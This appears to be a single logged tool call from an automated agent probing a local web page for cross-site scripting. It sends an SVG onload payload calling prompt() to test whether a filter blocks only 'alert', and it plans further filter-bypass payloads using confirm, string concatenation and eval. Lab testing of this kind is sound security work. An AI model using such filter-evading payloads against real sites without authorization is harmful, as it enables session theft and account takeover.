# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~3s, check if prompt('XSS') passes the filter to confirm only alert is blocked","directly_call_identifier":"test_prompt_bypass","directly_call_tool_name":"do_http_request","directly_call_tool_params":{"https":"auto","method":"GET","query-params":"name=\u003csvg onload=prompt('XSS')\u003e","redirect-times":3,"show-request":"no","timeout":10,"url":"http://127.0.0.1:32861/page"},"next_movements":[{"content":"测试prompt/confirm/拼接/eval等绕过alert过滤的payload","id":"xss_bypass_probe","op":"add"}]}
```

